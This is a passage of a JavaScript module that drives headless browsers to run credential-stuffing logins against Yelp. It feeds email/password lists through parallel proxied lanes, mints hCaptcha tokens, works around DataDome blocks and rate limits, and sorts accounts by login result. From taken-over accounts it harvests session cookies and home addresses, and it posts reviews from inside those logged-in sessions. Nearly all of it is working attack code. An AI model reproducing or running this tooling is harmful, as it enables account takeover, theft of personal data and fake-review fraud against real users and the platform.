          domain: c.domain ? String(c.domain) : '.yelp.com',
          path: c.path ? String(c.path) : '/',
          secure: c.secure !== false,
          httpOnly: !!c.httpOnly,
        };
        if (Number.isFinite(Number(c.expires)) && Number(c.expires) > 0) params.expires = Number(c.expires);
        try { await withDeadline(B.sendS(lane, 'Network.setCookie', params), 1500); } catch (e) { /* best effort per cookie */ }
      }
    }

    // Navigate once. Page.navigate is bounded: a hung CDP must not block recon.
    await withDeadline(B.sendS(lane, 'Page.navigate', { url: 'https://www.yelp.com/profile' }), Math.min(8000, left()));

    // Fast path: a logged-out profile redirects to /login (or renders #ajax-login)
    // within a few seconds. Return immediately and let the caller log in inside
    // this same browser.
    let last = null;
    const fastEnd = Date.now() + Math.min(8000, Math.max(1000, left()));
    while (Date.now() < fastEnd) {
      await delay(400);
      last = await readState(fastEnd - Date.now());
      if (last && last.login) {
        return { loggedIn: false, loginRequired: true, reason: 'login_redirect', url: state.url, state: snapshot() };
      }
      if (last && last.userDetails) break;
    }

    // /profile is Account Settings when logged in; it does NOT redirect to
    // /user_details. Follow /user_details, which only resolves to
    // /user_details?userid=... for an authenticated session.
    if (!last || !last.userDetails) {
      if (left() <= 500) return { loggedIn: false, loginRequired: false, reason: 'profile_check_timeout', timedOut: true, url: state.url, state: snapshot() };
      await withDeadline(B.sendS(lane, 'Page.navigate', { url: 'https://www.yelp.com/user_details' }), Math.min(8000, left()));
      const end = Date.now() + Math.max(500, left());
      while (Date.now() < end) {
        await delay(400);
        last = await readState(end - Date.now());
        if (last && last.login) {
          return { loggedIn: false, loginRequired: true, reason: 'login_redirect', url: state.url, state: snapshot() };
        }
        if (last && last.userDetails) break;
      }
    }

    const cookies = await withDeadline(B.sendS(lane, 'Network.getAllCookies', {}), Math.min(3000, Math.max(500, left())));
    const list = (cookies && cookies.result && cookies.result.cookies) || [];
    const own = list.filter(c => c && /(^|\.)yelp\.com$/.test(String(c.domain || '')));
    state.hasZss = own.some(c => c && (c.name === 'zss' || c.name === 'ys') && c.value);
    const session = await withDeadline(captureSession(B, lane, o.ip), Math.min(3000, Math.max(500, left())));

    if (last && last.userDetails && state.hasZss && session) {
      let stats = null;
      let homeAddress = null;
      if (o.readStats) {
        // One fetch of /profile (+ /user_details fallback) per session sync;
        // the caller throttles this to stale/missing profiles only.
        const raw = await withDeadline(B.ev(lane, PROFILE_FULL_IN_PAGE), Math.min(8000, Math.max(1000, left())));
        try {
          const j = JSON.parse(raw || 'null');
          if (j && j.s === 200) {
            const asNum = v => (v === null || v === undefined || v === '' ? null : Number(v));
            stats = {
              name: String(j.name || ''),
              reviews: Number.isFinite(asNum(j.reviews)) ? asNum(j.reviews) : null,
              photos: Number.isFinite(asNum(j.photos)) ? asNum(j.photos) : null,
              friends: Number.isFinite(asNum(j.friends)) ? asNum(j.friends) : null,
              avatar: !!j.avatar,
              elite: !!j.elite,
              profileUrl: String(j.profileUrl || ''),
            };
            homeAddress = j.homeAddress || null;
            if (!stats.profileUrl) {
              const um = String(state.url || '').match(/user_details\?userid=([A-Za-z0-9_-]+)/);
              if (um) stats.profileUrl = 'https://www.yelp.com/user_details?userid=' + um[1];
            }
          }
        } catch (e) { /* profile stats are best effort */ }
      }
      if (!homeAddress && session.location) homeAddress = formatAddress(session.location);
      return {
        loggedIn: true, loginRequired: false, session, stats, homeAddress,
        url: state.url, state: snapshot(),
      };
    }
    if (last && last.login) {
      return { loggedIn: false, loginRequired: true, reason: 'login_redirect', url: state.url, state: snapshot() };
    }
    return {
      loggedIn: false,
      loginRequired: false,
      challenge: !!(last && last.challenge),
      url: state.url,
      reason: last ? 'profile_check_inconclusive' : 'profile_check_timeout',
      timedOut: !last,
      state: snapshot(),
    };
  } catch (e) {
    return {
      loggedIn: false, loginRequired: false,
      error: String((e && e.message) || e).slice(0, 120),
      reason: 'profile_check_timeout',
      state: snapshot(),
    };
  }
}

// Pure response classification (playbook modules/02 taxonomy):
// - "incorrect" + error_fields=password is a real credential rejection and wins
//   over require_link/magic_link flags.
// - "We had some trouble sending a login link" is route/delivery noise, retry
//   on the same exit; it is NOT device 2FA and must not rotate the exit.
// - "We need to confirm it's really you" / require_link / magic_link is `link`
//   (dirty-exit / email-confirmation signal, never a credential verdict).
function classifyLoginResponse({ status, text, js }) {
  if (status === 429) return 'r429';
  if (status === 403 || status === 407) return 'block';
  if (js && js.success === true) return 'ok';
  if (/has been closed/i.test(text)) return 'closed';
  if (js && js.error_fields && js.error_fields.indexOf('password') >= 0 && /incorrect/i.test(text)) return 'badpass';
  if (/unable to log you in/i.test(text)) return 'unable';
  if (/trouble sending a (login|magic) link/i.test(text)) return 'noise';
  if ((js && (js.require_link || js.magic_link))
      || /confirm it(?:'|’)?s really you|we need to confirm|login link|magic link/i.test(text)) return 'link';
  return 'fail';
}

async function parseLogin(B, lane, cred, o) {
  const csrf = o.csrf;
  const t0 = Date.now();
  const tok = await mint(B, lane);
  const tokMs = Date.now() - t0;
  if (!tok) return { state: 'tokfail', tokLen: 0, tokMs, postMs: 0 };
  const tp = Date.now();
  const raw = await B.ev(lane, `(async function(){
    try {
      var b=new URLSearchParams();
      b.set('csrftok', ${JSON.stringify(csrf)});
      b.set('email', ${JSON.stringify(cred.email)});
      b.set('password', ${JSON.stringify(cred.pass)});
      b.set('hcaptcha_response', ${JSON.stringify(tok)});
      var r=await fetch(${JSON.stringify(o.postPath)}, {method:'POST',credentials:'include',headers:{'Content-Type':'application/x-www-form-urlencoded','X-Requested-With':'XMLHttpRequest'},body:b.toString()});
      return JSON.stringify({status:r.status,body:(await r.text()).slice(0,900)});
    } catch(e){ return JSON.stringify({status:-1,body:'fetch:'+e.message}); }
  })()`);
  const postMs = Date.now() - tp;
  let r = {}; try { r = JSON.parse(raw || '{}'); } catch (e) {}
  let js = null; try { js = JSON.parse(r.body || 'null'); } catch (e) {}
  const text = (js && (js.errors || []).join(' ')) || (r.body || '');
  const out = { status: r.status, body: text.slice(0, 180), tokLen: tok.length, tokMs, postMs };
  return { ...out, state: classifyLoginResponse({ status: r.status, text, js }) };
}

// accounts: [{email,pass}] — gọi tuần tự trên từng lane, song song giữa các lane.
async function loginFarm(o = {}) {
  const accounts = (o.accounts || []).filter(a => a && a.email && a.pass);
  if (!accounts.length) return { rows: [], stats: { n: 0 } };
  const lanesN = Math.max(1, Math.min(Number(o.lanes || 2), 6));
  const tz = o.tz || 'America/Chicago', locale = o.locale || 'en-US';
  const sitekey = o.sitekey || DEFAULT_SITEKEY;
  const postPath = o.postPath || DEFAULT_POST;
  const budget = Number(o.budget || 250);
  const onRow = typeof o.onRow === 'function' ? o.onRow : null;
  const log = typeof o.log === 'function' ? o.log : () => {};
  const t0 = Date.now();
  const ownsBrowser = !o.browser;
  const B = o.browser || await openBrowser({ proxy: o.proxy, cacheDir: o.cacheDir, profileDir: o.profileDir, assets: o.assets !== false, seed: o.seed });
  const rows = [];
  const waiters = [];
  let posted = 0, success = 0, link = 0, bad = 0, tokfail = 0, aborted = null;

  const lanes = [];
  for (let i = 0; i < lanesN; i++) lanes.push({ idx: i, sid: null, tid: null, dark: false, pause: 0, csrf: '', posted: 0, tokStreak: 0 });

  try {
    for (const lane of lanes) {
      if (lane.idx === 0) { lane.tid = B.first; }
      else {
        const c = await B.send('Target.createTarget', { url: 'about:blank' });
        lane.tid = c && c.result && c.result.targetId;
      }
      const a = lane.tid && await B.send('Target.attachToTarget', { targetId: lane.tid, flatten: true });
      lane.sid = a && a.result && a.result.sessionId;
      if (!lane.sid) lane.dark = true;
      else await setupTab(B, lane, { tz, locale, assets: o.assets !== false, blockHeavyAssets: o.blockHeavyAssets === true });
    }
    // Lane 0 hydrate trước để phát hiện DataDome sớm, các lane còn lại song song.
    const ok0 = await hydrate(B, lanes[0], 3);
    if (!ok0) throw new Error('hydrate lane0');
    await Promise.all(lanes.slice(1).filter(l => !l.dark).map(async l => { if (!(await hydrate(B, l, 2))) l.dark = true; }));
    for (const l of lanes) {
      if (l.dark) continue;
      const ar = await arm(B, l, sitekey);
      l.csrf = await csrfOf(B, l);
      log('lane', { lane: l.idx, arm: ar, csrf: l.csrf.length });
      if (ar === 'no-api' || /^err/.test(ar) || !l.csrf) l.dark = true;
    }
    if (!lanes.some(l => !l.dark)) throw new Error('all lanes dead');

    const active = lanes.filter(l => !l.dark);
    let cursor = 0;
    let stop = false;

    async function laneLoop(lane) {
      while (!stop) {
        const i = cursor++;
        if (i >= accounts.length) return;
        if (posted >= budget) return;
        if (lane.pause > Date.now()) await sleep(lane.pause - Date.now());
        const cred = accounts[i];
        let row = null;
        for (let attempt = 0; attempt < 4 && !stop; attempt++) {
          if (attempt && lane.csrf && lane.posted % 25 === 0) {
            await hydrate(B, lane, 1).catch(() => false);
            lane.csrf = await csrfOf(B, lane);
            await arm(B, lane, sitekey);
          }
          const r = await parseLogin(B, lane, cred, { csrf: lane.csrf, postPath });
          lane.posted++; posted++;
          row = { email: cred.email, pass: cred.pass, ...r, lane: lane.idx, ip: o.ip || '', at: new Date().toISOString() };
          if (r.state === 'r429') {
            if (o.fastFail === true) break;
            lane.pause = Date.now() + 60000; lane.csrf = await csrfOf(B, lane); continue;
          }
          if (r.state === 'block') { lane.dark = true; if (!lanes.some(l => !l.dark)) { stop = true; aborted = 'block'; } break; }
          if (r.state === 'tokfail') {
            tokfail++; lane.tokStreak++;
            await arm(B, lane, sitekey);
            await sleep(600);
            if (lane.tokStreak >= 3) { lane.dark = true; if (!lanes.some(l => !l.dark)) { stop = true; aborted = 'captcha'; } break; }
            continue;
          }
          lane.tokStreak = 0;
          if (r.state === 'noise') { lane.csrf = await csrfOf(B, lane); await sleep(400); continue; }
          if (r.state === 'unable' && attempt < 2) { await sleep(800); continue; }
          break;
        }
        if (!row) continue;
        if (row.state === 'ok') {
          row.session = await captureSession(B, lane, o.ip);
          const has = (row.session.cookies || []).some(c => (c.name === 'zss' || c.name === 'ys') && c.value);
          if (!has) { row.state = 'nozss'; }
        }
        if (row.state === 'ok') {
          success++;
          row.homeAddress = row.homeAddress || formatAddress(row.session.location);
          if (o.profile) {
            const pr = await B.ev(lane, PROFILE_FULL_IN_PAGE);
            try { row.stats = JSON.parse(pr); } catch (e) { row.stats = { s: -1 }; }
            if (row.stats && row.stats.s === 200) {
              if (!row.stats.profileUrl) {
                const lk = await B.ev(lane, `(() => { const a = document.querySelector('a[href*="user_details?userid="]'); return (a && a.href) || ''; })()`).catch(() => '');
                row.stats.profileUrl = String(lk || '').trim();
              }
              if (row.stats.homeAddress) row.homeAddress = row.stats.homeAddress;
            }
          }
          // Cho phép caller dùng chính page đang đăng nhập (create review trong browser) TRƯỚC khi xoá cookie.
          try {
            const w = onRow ? onRow(row, { lane, B }) : null;
            if (w && typeof w.then === 'function') await w;
          } catch (e) { log('onRow_err', { email: row.email, err: String(e && e.message || e) }); }
          if (!o.keepBrowser && !o.profileDir) { try { await B.sendS(lane, 'Network.clearBrowserCookies', {}); } catch (e) {} }
          if (lane.posted % 25 === 0) { lane.csrf = await csrfOf(B, lane); }
        } else {
          if (row.state === 'link') link++;
          if (row.state === 'badpass' || row.state === 'closed') bad++;
          if (!onRow) rows.push(row);
          else { try { const w = onRow(row, { lane, B }); if (w && typeof w.then === 'function') waiters.push(w); } catch (e) {} }
        }
      }
    }

    await Promise.all(active.map(laneLoop));
    if (waiters.length) await Promise.allSettled(waiters);
  } finally {
    // Keep the browser only when asked AND a login actually succeeded; a failed
    // login must not leak a Chrome process.
    if (!o.keepBrowser || success === 0) B.close();
  }
  const summary = {
    n: accounts.length, posted, success, link, bad, tokfail, aborted,
    ms: Date.now() - t0, rows: rows.length,
    perMin: posted ? +(posted / ((Date.now() - t0) / 60000)).toFixed(1) : 0,
  };
  return { rows, stats: summary, browser: o.keepBrowser ? B : null };
}

// Tạo review ngay trong page đang login (cùng cookie/IP) — fallback đáng tin nhất.
async function createInPage(B, lane, payload) {
  const raw = await B.ev(lane, CREATE_IN_PAGE(payload));
  let o = {}; try { o = JSON.parse(raw || '{}'); } catch (e) {}
  return { status: o.s || 0, text: String(o.b || '') };
}

module.exports = { loginFarm, openBrowser, createInPage, captureSession, setupTab, hydrate, arm, mint, csrfOf, checkProfileSession, classifyLoginResponse, relay, pipeRelay, windowSizeFor, locationFromCookies, formatAddress, PROFILE_IN_PAGE, PROFILE_FULL_IN_PAGE, DEFAULT_POST, HEAVY_ASSET_PATTERNS };
